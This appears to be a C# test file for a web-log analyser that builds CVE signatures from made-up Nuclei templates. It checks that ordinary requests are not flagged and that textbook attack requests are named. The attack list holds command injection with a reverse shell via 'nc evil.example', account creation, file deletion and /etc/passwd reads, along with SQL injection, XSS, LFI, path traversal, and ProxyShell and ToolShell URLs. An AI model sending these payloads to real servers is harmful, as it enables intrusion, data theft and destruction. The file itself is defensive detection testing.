using NetLogEyes.Core.Analysis;
using System.IO.Compression;
using System.Net;
using System.Text;
using NetLogEyes.Core.Signatures;

namespace NetLogEyes.Core.Tests;

// Making signatures from Nuclei templates (REQUIREMENTS 10.13). The
// templates here are made up, in the shape of the real ones.
public class NucleiDistillerTests
{
    private static string Template(string cve, string http, string severity = "high") => $$$"""
        id: {{{cve}}}
        info:
          name: Made-up Product - Made-up Flaw
          severity: {{{severity}}}
          classification:
            cve-id: {{{cve}}}
        http:
        {{{http}}}
        """;

    private static string Path(params string[] paths) =>
        "  - method: GET\n    path:\n" + string.Concat(paths.Select(p => $"      - '{p}'\n"));

    private static MemoryStream Zip(params (string Name, string Text)[] files)
    {
        var m = new MemoryStream();
        using (var z = new ZipArchive(m, ZipArchiveMode.Create, leaveOpen: true))
            foreach (var (name, text) in files)
                using (var w = new StreamWriter(z.CreateEntry(name).Open())) w.Write(text);
        m.Position = 0;
        return m;
    }

    private static IReadOnlyList<CveSignature> Distill(params string[] templates) =>
        NucleiDistiller.Distill(Zip(templates.Select((t, i) => ($"main/http/cves/{i}.yaml", t)).ToArray())).Signatures;

    [Fact]
    public void A_path_template_gives_its_path_and_query()
    {
        var s = Assert.Single(Distill(Template("CVE-2020-0001", Path("{{BaseURL}}/Made/Up/Export.php?file=../secret-report"), "critical")));
        Assert.Equal(("CVE-2020-0001", "Made-up Product - Made-up Flaw", "Critical", "", "/made/up/export.php", "file=../secret-report"),
            (s.TemplateId, s.Name, s.Severity, s.Method, s.Path, s.Query));
        Assert.Equal(new[] { "CVE-2020-0001" }, s.Cves);
    }

    [Fact]
    public void A_raw_template_gives_its_request_line()
    {
        var raw = "  - raw:\n      - |\n        @timeout: 20s\n        POST /made/up/save.cgi?to=../up.php HTTP/1.1\n        Host: {{Hostname}}\n\n        a=GET /other HTTP/1.1\n";
        var s = Assert.Single(Distill(Template("CVE-2020-0001", raw)));
        Assert.Equal(("", "/made/up/save.cgi", "to=../up.php"), (s.Method, s.Path, s.Query!));
    }

    [Fact]
    public void Values_in_the_template_are_filled_in_and_the_rest_is_any_text()
    {
        var http = Path("{{BaseURL}}/made/{{part}}/export.php?id={{randstr}}&do=|run-command") + "    payloads:\n      part:\n        - upper\n        - lower\n";
        Assert.Equal(new[] { ("/made/lower/export.php", "id=*&do=|run-command"), ("/made/upper/export.php", "id=*&do=|run-command") },
            Distill(Template("CVE-2020-0001", http)).Select(s => (s.Path, s.Query!)));
    }

    [Theory]
    // What anyone's visitors ask for
    [InlineData("/")]
    [InlineData("/index.php")]
    [InlineData("/login")]
    [InlineData("/made/up/login.php")]
    [InlineData("/author-sitemap.xml")]
    [InlineData("/wp-login.php")]
    [InlineData("/wp-comments-post.php")]
    [InlineData("/wp-admin/admin-ajax.php?action=made_up_plugin_call")]
    [InlineData("/wp-json/made-up/v1/options")]
    [InlineData("/wp-content/plugins/made-up/readme.txt")]
    [InlineData("/wp-content/plugins/made-up/assets/script.js")]
    [InlineData("/index.php?id=12345678901")]
    // Some product's own page, which its users ask for too
    [InlineData("/made/up/export.php")]
    [InlineData("/made/up/export.php?report=GetCapabilities")]
    [InlineData("/index.php?rest_route=/wp/v2/pages&per_page=100")]
    [InlineData("/made-up-home-page.php")]
    // Nearly anything would match
    [InlineData("/{{randstr}}")]
    [InlineData("/wp-content/themes/{{theme}}/{{file}}.php")]
    [InlineData("/include/{{file}}.txt")]
    [InlineData("/made/up/{{a{{b}}}}/export.php")]
    public void Requests_that_say_nothing_are_left_out(string target) =>
        Assert.Empty(Distill(Template("CVE-2020-0001", Path("{{BaseURL}}" + target))));

    [Theory]
    [InlineData("/?x=../../../../etc/passwd")]
    [InlineData("/wp-admin/admin-ajax.php?action=show&img=../../../../etc/passwd")]
    [InlineData("/icons/.%2e/%2e%2e/%2e%2e/etc/passwd")]
    [InlineData("/made/up/list.php?id=4%27")]
    [InlineData("/made/up/export.php?name=%22%3e%3csvg")]
    [InlineData("/vendor/made-up/eval-stdin.php")]
    [InlineData("/wp-content/made-up/debug.log")]
    [InlineData("/made-up/WEB-INF/classes/app.xml")]
    public void An_attack_in_the_address_is_kept_whatever_the_page(string target) =>
        Assert.Equal("", Assert.Single(Distill(Template("CVE-2020-0001", Path("{{BaseURL}}" + target)))).Method);

    [Fact]
    public void A_request_many_CVEs_share_is_left_out()
    {
        string T(int i) => Template($"CVE-2020-000{i}", Path("{{BaseURL}}/shared/made/up.php?x=../../a"));
        Assert.Equal(4, Distill(T(1), T(2), T(3), T(4)).Count);
        Assert.Empty(Distill(T(1), T(2), T(3), T(4), T(5)));
    }

    [Fact]
    public void Only_readable_http_templates_with_a_CVE_count()
    {
        var good = Template("CVE-2020-0001", Path("{{BaseURL}}/made/up/export.log"));
        var (signatures, counts) = NucleiDistiller.Distill(Zip(
            ("main/http/cves/a.yaml", good),
            ("main/network/b.yaml", good),
            ("main/http/c.txt", good),
            ("main/http/d.yaml", good.Replace("cve-id: CVE-2020-0001", "cwe-id: CWE-1")),
            ("main/http/e.yaml", good + "\n  - [broken: {"),
            ("main/http/f.yaml", good + "\n# " + new string('x', 1_000_001))));
        Assert.Single(signatures);
        Assert.Equal((2, 1), (counts.CveTemplates, counts.Unreadable));
    }

    // ---------- the installed set ----------

    [Fact]
    public void The_signatures_that_come_with_the_application_find_well_known_probes()
    {
        using var f = typeof(CveSignatures).Assembly.GetManifestResourceStream("cve-signatures.json.gz")!;
        Assert.InRange(f.Length, 50_000, 1_000_000);
        var set = CveSignatures.Read(f);
        Assert.True(set.Signatures.Count > 1500);
        Assert.Equal(set.Signatures.Count, NucleiDistiller.Sift(set).Signatures.Count);   // made by today's rules
        var m = new CveMatcher(set.Signatures, "t");
        string Of(string method, string path, string? query = null) => CveMatcher.CveText(m.Match(method, path, query));
        Assert.Contains("CVE-2017-9841", Of("POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"));
        Assert.Contains("CVE-2021-41773", Of("GET", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"));
        foreach (var page in new[] { "/", "/index.html", "/index.php", "/login", "/robots.txt", "/favicon.ico", "/sitemap.xml",
                     "/wp-login.php", "/xmlrpc.php", "/blog/a-post", "/css/site.css", "/api/users", "/default.aspx" })
        {
            Assert.Equal("", Of("GET", page));
            Assert.Equal("", Of("POST", page, "page=2&q=garden+chairs"));
        }
    }

    // Requests that ordinary use of some product makes (Peggy's list).
    private const string Ordinary = """
        POST /autodiscover/autodiscover.xml   Outlook finding its Exchange mailbox
        POST /contactus.php   contact form
        POST /customer/account/createpost   Magento: sign up
        POST /customer/account/createpost/   Magento: sign up, trailing slash
        POST /customer/account/editpost   Magento: edit account
        GET /_api/web/siteusers   SharePoint REST: site users
        GET /ReportServer/Pages/ReportViewer.aspx   SSRS: opening a report
        GET /ReportServer/Pages/ReportViewer.aspx?%2fSales%2fMonthly&rs:Command=Render   SSRS: opening a report
        GET /index.php?rest_route=/wp/v2/pages&per_page=100   WordPress plain permalinks, page list
        POST /index.php?option=com_users&task=user.register   Joomla: sign up
        GET /tiki-index.php   Tiki home page
        GET /tiki-index.php?page=HomePage   Tiki page
        GET /userlogin.asp   ASP login page
        GET /category_view.php   shop category page
        GET /geoserver/ows?service=WFS&version=1.0.0&request=GetCapabilities   map client
        POST /geoserver/wms   map client
        GET /secure/ViewUserHover.jspa?username=sam   Jira: pointing at a name
        GET /pages/createpage.action   Confluence: create page
        GET /emby/users/public   Emby: login screen
        POST /lib/ajax/service.php?sesskey=AbC123&info=core_course_get_enrolled_courses_by_timeline_classification   Moodle: dashboard
        POST /api/v1/chart/data   Superset: each chart
        POST /api/stripe/webhook   Stripe calling a site
        POST /api/auth/sign-in/email   Better Auth: login
        POST /api/query   generic API
        POST /api/json   generic API
        POST /api/echo   generic API
        GET /   home
        GET /index.php   home
        GET /wp-login.php   WordPress
        POST /xmlrpc.php   WordPress
        GET /about.aspx   page
        GET /blog/post-1   page
        GET /connector.php?cmd=ls&target=l1_Lw&_=1   elFinder: list a folder
        GET /wp-admin/admin-ajax.php?action=mk_file_folder_manager&cmd=ls&target=l1_Lw   WP File Manager: list
        GET /connector.php?cmd=rm&targets[]=l1_YQ   elFinder: delete a file
        GET /connector.php?cmd=ping&target=x   elFinder: ping
        GET /filemanager.aspx?command=dir&path=/docs   file manager
        GET /api/run?command=echo   API
        GET /shop?page=2&id[]=7   array parameter
        GET /shop?page=2&cat[]=3&cat[]=4   array parameter
        GET /shop?page=2&cat%5B%5D=3   array parameter, encoded
        GET /shop?sort=1&cat   bare parameter
        GET /item?page=2&id-type=3   parameter starting with id
        GET /item?page=2&cat.id=3   parameter starting with cat
        GET /item?page=2&amp;id=7   link with &amp; left in
        GET /item?page=2&id=7   ordinary link
        GET /item?page=2&cat=7   ordinary link
        GET /api/items?fields=title;id;date   field list
        GET /api/items?fields=title|id|date   field list
        GET /api/items?sort=name%7Cid   sort list
        GET /search?q=dogs+%26+cat+food   search
        GET /search?q=salt+%26+id+cards   search
        GET /odata/Items?$select=id,name   OData
        GET /odata/Items?$filter=id+eq+5   OData
        GET /search?q="create+a+site"   quoted search
        GET /search?q=javascript:+the+good+parts   search
        GET /search?q=union+select+committee   search
        GET /go?url=ftp://files.example.com/a.zip   redirect to ftp
        GET /css?family=Roboto|Open+Sans   fonts
        GET /logout?return=https://www.example.com/   logout link
        GET /Account/Logoff?returnUrl=%2f   logout link
        GET /login?next=/projects/   login link
        GET /login?ReturnUrl=https%3a%2f%2fwww.example.com%2fa   login link
        GET /redirect.php?url=https://www.example.com/   redirect
        GET /exchweb/bin/redir.asp?URL=https://www.example.com/   Outlook redirect
        GET /ads/www/delivery/lg.php?dest=https://www.example.com   ad click
        GET /directory_items.json?period=all&order=likes_received   Discourse
        GET /auth/realms/master/protocol/openid-connect/auth?client_id=account&redirect_uri=https://www.example.com   Keycloak
        GET /logs/app.log   log file
        GET /downloads/backup.zip   backup
        GET /changelog.txt   text
        GET /files/O'Brien.pdf   apostrophe
        GET /search?q=O'Brien   apostrophe
        GET /awstats/awredir.pl?url=www.example.com   awstats
        GET /arrivals/list.aspx?from=1&to=2   page
        GET /search?q=diet+%26+type+2+diabetes   search
        GET /search?q=ethernet+%26+cat+5+cable   search
        GET /search?q=cat6+%7C+cat+5   search
        GET /ticket?title=Login+error+%7C+ID+4521   page title
        GET /search?q=python+%26+bash   search
        GET /jobs?skills=python%7Cbash%7Cpowershell   skills list
        GET /api/items?fields=address1|id|name   field list
        GET /api/items?fields=address1;id   field list
        GET /api/items?sort=2|id   sort list
        GET /search?q=javascript:+node.js+tutorial   search
        GET /search?q=JavaScript:+async/await   search
        GET /search?q=JavaScript:+Array.map   search
        GET /shop?page=1&&id=7&cat=3   doubled separator
        GET /shop?page=1&&id   doubled separator, bare
        GET /shop?page=1&amp;&amp;cat[]=3   doubled &amp;
        GET /item?page=2&ls=5&ping[]=1   parameters named as commands
        GET /a?b=1&c=2&d=x%26y   encoded &
        GET /r%26d/id   path with &
        GET /cats%20%26%20dogs/cat%204   path with &
        GET /connector.php?cmd=open&target=l1_Lw&init=1   elFinder
        GET /connector.php?cmd=info&targets[]=l1_Lw&compare=1   elFinder
        GET /odata/Items?$filter=id+eq+5+and+type+eq+2   OData
        GET /odata/Items?$filter=(price+gt+1)+and+(1+eq+1)   OData
        GET /search?q=black+%26+white   search
        GET /search?q=AT%26T   search
        GET /search?q=M%26S;+sale   search
        """;

    // Textbook attacks (Peggy's list, less those that look like something
    // ordinary: STATUS says which).
    private const string Attacks = """
        GET /ping.aspx?ip=192.0.2.1%26dir+C:\   Windows: list a drive
        GET /ping.aspx?ip=192.0.2.1%26type+C:\inetpub\wwwroot\web.config   Windows: read a file
        GET /ping.aspx?ip=192.0.2.1%26type+web.config   Windows: read a file
        GET /ping.aspx?ip=192.0.2.1%7Cnet+user   Windows: list users
        GET /ping.aspx?ip=192.0.2.1%26net+user+x+y+/add   Windows: add a user
        GET /ping.aspx?ip=192.0.2.1%26cmd.exe   Windows: shell
        GET /ping.aspx?ip=192.0.2.1;ping+evil.example   call home
        GET /ping.aspx?ip=192.0.2.1;nc+evil.example+4444   reverse shell
        GET /ping.aspx?ip=192.0.2.1;rm+index.php   delete
        GET /ping.aspx?ip=192.0.2.1;cat+index.php   read a file
        GET /ping.aspx?ip=192.0.2.1;echo+pwned   echo test
        GET /ping.aspx?ip=192.0.2.1;cat+/etc/passwd   read a file
        GET /ping.aspx?ip=192.0.2.1;ls+-la   list
        GET /ping.aspx?ip=;ls   list
        GET /ping.aspx?ip=192.0.2.1;whoami   whoami
        GET /ping.aspx?ip=192.0.2.1;/bin/cat+/etc/passwd   full path
        GET /ping.aspx?ip=192.0.2.1%0Aid   newline
        GET /shell.aspx?cmd=dir+C:\   web shell
        GET /shell.aspx?cmd=net+user   web shell
        GET /shell.aspx?cmd=tasklist   web shell
        GET /shell.aspx?cmd=/bin/cat+/etc/passwd   web shell, full path
        GET /shell.aspx?cmd[]=whoami   web shell, array
        GET /item?id=1;drop+table+users--   SQL, no quote
        GET /item?id=1';drop/**/table/**/users--   SQL, comments for spaces
        GET /item?id=1';drop+table+users--   SQL
        GET /item?id=1+union/**/select/**/1,2   SQL
        GET /item?id=1+union+select+password+from+users   SQL
        GET /item?id=1+UnIoN+AlL+SeLeCt+NuLl   SQL
        GET /item?id=1'+and+'1'='1   SQL
        GET /go?u=javascript:alert(1)   XSS
        GET /go?u=javascript:void+0;alert(1)   XSS
        GET /go?u=javascript:alert%60 1%60   XSS
        GET /index.php?page=/etc/passwd   LFI
        GET /index.php?page=/etc/passwd%00.html   LFI
        GET /index.php?page=file:///etc/passwd   LFI
        GET /index.php?page=//etc//passwd   LFI
        GET /index.php?page=C:\Windows\win.ini   LFI, Windows
        GET /autodiscover/autodiscover.json?@evil.example/owa/?&Email=autodiscover/autodiscover.json%3F@evil.example   ProxyShell
        POST /autodiscover/autodiscover.json?@evil.example/PowerShell/?X-Rps-CAT=AA&Email=autodiscover/autodiscover.json%3F@evil.example   ProxyShell, PowerShell
        GET /autodiscover/autodiscover.json?@evil.example/mapi/nspi   ProxyShell, no Email
        POST /_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx   ToolShell
        POST /_layouts/15/ToolPane.aspx?DisplayMode=Edit&foo=/ToolPane.aspx   ToolShell, other name
        """;

    [Fact]
    public void Textbook_attacks_are_named()
    {
        var missed = new List<string>();
        foreach (var line in Attacks.Split('\n').Select(l => l.TrimEnd('\r')))
        {
            var t = line.Split("   ")[0].Split(' ', 2)[1].Split('?', 2);
            if (ThreatSignals.Of(t[0], t[1]) is null && CveSignatures.Current.Match(line.Split(' ')[0], t[0], t[1]).Count == 0) missed.Add(line);
        }
        Assert.True(missed.Count == 0, string.Join("\n", missed));
    }

    [Fact]
    public void No_signature_matches_ordinary_use_of_a_product()
    {
        var m = CveSignatures.Current;
        var wrong = new List<string>();
        foreach (var line in Ordinary.Split('\n').Select(l => l.TrimEnd('\r')))
        {
            var request = line.Split("   ")[0].Split(' ');
            var target = request[1].Split('?', 2);
            var found = CveMatcher.CveText(m.Match(request[0], target[0], target.Length > 1 ? target[1] : null));
            if (found != "") wrong.Add(line + ": " + found);
            if (ThreatSignals.Of(target[0], target.Length > 1 ? target[1] : null) is { } threat) wrong.Add(line + ": " + threat);
        }
        Assert.True(wrong.Count == 0, string.Join("\n", wrong));
    }

    [Theory]
    [InlineData("GET", "/autodiscover/autodiscover.json?@evil.example/owa/?&Email=autodiscover/autodiscover.json%3F@evil.example", "CVE-2021-34473")]
    [InlineData("POST", "/autodiscover/autodiscover.json?@evil.example/powershell/?X-Rps-CAT=AAAA&Email=autodiscover/autodiscover.json%3F@evil.example", "CVE-2021-34473")]
    [InlineData("POST", "/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx", "CVE-2025-53770")]
    [InlineData("POST", "/_layouts/16/ToolPane.aspx/abc?DisplayMode=Edit&a=/ToolPane.aspx", "CVE-2025-53770")]
    [InlineData("POST", "/_layouts/15/ToolPane.aspx?DisplayMode=Edit&foo=/ToolPane.aspx", "CVE-2025-53770")]
    [InlineData("GET", "/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=0&cache1", "CVE-2023-22515")]
    [InlineData("GET", "/hax?jsp=/app/rest/server;.jsp", "CVE-2024-27198")]
    [InlineData("POST", "/_layouts/15/ToolPane.aspx?DisplayMode=Edit", "")]   // SharePoint's own
    [InlineData("GET", "/autodiscover/autodiscover.json?Email=a%40example.com&Protocol=ActiveSync", "")]
    public void Attacks_added_by_hand_are_named(string method, string target, string cve)
    {
        var t = target.Split('?', 2);
        Assert.Equal(cve, CveMatcher.CveText(CveSignatures.Current.Match(method, t[0], t[1])));
    }

    private sealed class Stalled : Stream
    {
        public override async ValueTask<int> ReadAsync(Memory<byte> buffer, CancellationToken ct = default)
        {
            await Task.Delay(Timeout.Infinite, ct);
            return 0;
        }
        public override int Read(byte[] buffer, int offset, int count) => throw new NotSupportedException();
        public override bool CanRead => true;
        public override bool CanSeek => false;
        public override bool CanWrite => false;
        public override long Length => throw new NotSupportedException();
        public override long Position { get => throw new NotSupportedException(); set => throw new NotSupportedException(); }
        public override void Flush() { }
        public override long Seek(long offset, SeekOrigin origin) => throw new NotSupportedException();
        public override void SetLength(long value) => throw new NotSupportedException();
        public override void Write(byte[] buffer, int offset, int count) => throw new NotSupportedException();
    }

    private sealed class StalledAnswer : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct) =>
            Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK) { Content = new StreamContent(new Stalled()) });
    }

    [Fact]
    public async Task A_download_that_stalls_gives_up()
    {
        using var http = new HttpClient(new StalledAnswer());
        var refresh = CveSignatures.Refresh(http, TimeSpan.FromMilliseconds(200));
        Assert.Same(refresh, await Task.WhenAny(refresh, Task.Delay(TimeSpan.FromSeconds(20))));
        await Assert.ThrowsAnyAsync<OperationCanceledException>(() => refresh);
    }

    [Fact]
    public void A_set_survives_being_written_and_read()
    {
        var set = new SignatureSet(new DateOnly(2026, 12, 12), new[] { CveMatcherTests.Sig("CVE-2020-0001", "High", "/a", "b=<c>&d=é", "POST") });
        var m = new MemoryStream();
        CveSignatures.Write(set, m);
        m.Position = 0;
        var back = CveSignatures.Read(m);
        Assert.Equal(set.Taken, back.Taken);
        Assert.Equal((set.Signatures[0].Path, set.Signatures[0].Query, set.Signatures[0].Method),
            (back.Signatures[0].Path, back.Signatures[0].Query, back.Signatures[0].Method));
        Assert.Throws<InvalidDataException>(() => CveSignatures.Read(new MemoryStream(Encoding.ASCII.GetBytes("not a gzip"))));
    }

    private sealed class Answer(HttpStatusCode status, byte[] body) : HttpMessageHandler
    {
        public List<HttpRequestMessage> Asked { get; } = new();
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
        {
            Asked.Add(request);
            return Task.FromResult(new HttpResponseMessage(status) { Content = new ByteArrayContent(body) });
        }
    }

    [Fact]
    public async Task A_download_that_is_no_use_leaves_the_signatures_alone()
    {
        var before = CveSignatures.Current;
        var small = Zip(("main/http/a.yaml", Template("CVE-2020-0001", Path("{{BaseURL}}/made/up/export.log")))).ToArray();
        foreach (var (status, body, error) in new[]
                 {
                     (HttpStatusCode.NotFound, Array.Empty<byte>(), typeof(HttpRequestException)),
                     (HttpStatusCode.OK, Encoding.ASCII.GetBytes("<html>sign in</html>"), typeof(InvalidDataException)),
                     (HttpStatusCode.OK, small, typeof(InvalidDataException)),
                 })
        {
            var handler = new Answer(status, body);
            using var http = new HttpClient(handler);
            await Assert.ThrowsAsync(error, () => CveSignatures.Refresh(http));
            var asked = Assert.Single(handler.Asked);
            Assert.Equal("github.com", asked.RequestUri!.Host);
            Assert.Null(asked.Content);
        }
        Assert.Same(before, CveSignatures.Current);
    }
}
